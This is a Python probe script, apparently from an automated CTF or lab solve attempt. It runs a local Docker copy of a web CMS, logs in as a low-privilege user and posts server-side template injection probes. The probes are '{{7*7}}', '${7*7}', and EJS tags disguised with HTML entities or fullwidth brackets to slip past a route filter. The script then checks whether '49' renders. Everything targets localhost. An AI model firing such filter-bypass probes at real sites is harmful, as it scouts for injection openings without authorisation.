#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import hashlib
import http.cookiejar
import json
import os
import shutil
import signal
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "route_filter_ssti_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def sha256_hex(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute("update users set password_hash=? where username='reader'", (sha256_hex("readerpw"),))
        db.commit()
    finally:
        db.close()


def start_web(port: int) -> tuple[str, subprocess.Popen[bytes]]:
    name = f"whcms-codex09-route-{os.getpid()}"
    sh = """
set -euo pipefail
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-web
"""
    cmd = [
        "docker", "run", "--rm", "--name", name, "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{port}:3000",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint", "/bin/bash", IMAGE, "-lc", sh,
    ]
    return name, subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())


def fetch(opener: urllib.request.OpenerDirector, base: str, path: str, *, data: dict | None = None) -> dict:
    body = None
    headers = {}
    method = "GET"
    if data is not None:
        body = urllib.parse.urlencode(data, doseq=True).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        method = "POST"
    try:
        resp = opener.open(urllib.request.Request(base + path, data=body, headers=headers, method=method), timeout=5)
    except urllib.error.HTTPError as err:
        resp = err
    text = resp.read().decode("utf-8", "replace")
    return {"status": getattr(resp, "code", None), "location": resp.headers.get("Location"), "content_type": resp.headers.get("Content-Type"), "set_cookie": resp.headers.get("Set-Cookie"), "body": text}


def wait_ready(proc: subprocess.Popen[bytes], port: int) -> None:
    base = f"http://127.0.0.1:{port}"
    opener = urllib.request.build_opener(NoRedirect)
    deadline = time.time() + 25
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"web exited early rc={proc.returncode}")
        try:
            if fetch(opener, base, "/")["status"] == 200:
                return
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"web not ready: {last}")


def main() -> int:
    nonce = os.environ.get("WHCMS_RENDER_NONCE") or f"route{int(time.time())}"
    reset_runtime()
    port = free_port()
    name, proc = start_web(port)
    base = f"http://127.0.0.1:{port}"
    payloads = [
        ("hbs_body", f"rf-{nonce}-hbs", f"RF_{nonce}_A{{{{7*7}}}}B"),
        ("dollar_body", f"rf-{nonce}-dollar", f"RF_{nonce}_C${{7*7}}D"),
        ("mixed_no_angle_body", f"rf-{nonce}-mixed", f"RF_{nonce}_{{{{7*7}}}}_${{7*7}}"),
        ("entity_ejs_body", f"rf-{nonce}-entity", f"RF_{nonce}_&lt;%= 7*7 %&gt;"),
        ("fullwidth_angle_body", f"rf-{nonce}-fw", f"RF_{nonce}_＜%= 7*7 %＞"),
        ("hbs_title", f"RF_TITLE_{nonce}_{{{{7*7}}}}", f"body-{nonce}"),
        ("entity_title", f"RF_TITLE_{nonce}_&lt;%= 7*7 %&gt;", f"body-entity-{nonce}"),
    ]
    report = {"nonce": nonce, "submissions": [], "rows": [], "pages": {}, "checks": {}}
    try:
        wait_ready(proc, port)
        jar = http.cookiejar.CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect)
        login = fetch(opener, base, f"/login?{urllib.parse.urlencode({'username': 'reader', 'password': 'readerpw'})}")
        report["login"] = {k: login[k] for k in login if k != "body"}
        for label, title, body in payloads:
            resp = fetch(opener, base, "/dashboard/posts", data={"title": title, "body": body, "public": "1"})
            report["submissions"].append({"label": label, "title": title, "body": body, "response": {k: resp[k] for k in resp if k != "body"}, "body_head": resp["body"][:220]})
        db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
        try:
            report["rows"] = [
                dict(zip(["id", "title", "body", "public", "author", "created_at"], row))
                for row in db.execute("select id,title,body,public,author,created_at from posts where title like ? or body like ? order by id", (f"%{nonce}%", f"%{nonce}%")).fetchall()
            ]
            # The real route stores member posts as private. Flip only the copied local
            # nonce rows public so the unauthenticated display renderer can be tested.
            db.executemany("update posts set public=1 where id=?", [(row["id"],) for row in report["rows"]])
            db.commit()
            for row in report["rows"]:
                row["public_after_local_flip"] = 1
        finally:
            db.close()
        anon = urllib.request.build_opener(NoRedirect)
        report["pages"]["/"] = fetch(anon, base, "/")
        for row in report["rows"]:
            report["pages"][f"/post/{row['id']}"] = fetch(anon, base, f"/post/{row['id']}")
    finally:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=docker_env())
        if proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.send_signal(signal.SIGKILL)
                proc.wait(timeout=3)
    for path, page in report["pages"].items():
        text = page["body"]
        report["checks"][path] = {
            "status": page["status"],
            "has_nonce": nonce in text,
            "hbs_raw": "{{7*7}}" in text,
            "dollar_raw": "${7*7}" in text,
            "entity_raw": "&lt;%= 7*7 %&gt;" in text,
            "entity_double_escaped": "&amp;lt;%= 7*7 %&amp;gt;" in text,
            "fullwidth_raw": "＜%= 7*7 %＞" in text,
            "evaluated_49": any(x in text for x in [f"RF_{nonce}_A49B", f"RF_{nonce}_C49D", f"RF_TITLE_{nonce}_49"]),
        }
    summary = {
        "nonce": nonce,
        "accepted_count": len(report["rows"]),
        "submission_statuses": {s["label"]: s["response"]["status"] for s in report["submissions"]},
        "row_ids": [r["id"] for r in report["rows"]],
        "evaluated_pages": [p for p, c in report["checks"].items() if c["evaluated_49"]],
        "raw_delimiter_pages": [p for p, c in report["checks"].items() if c["hbs_raw"] or c["dollar_raw"] or c["entity_raw"] or c["fullwidth_raw"]],
        "double_escaped_pages": [p for p, c in report["checks"].items() if c["entity_double_escaped"]],
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
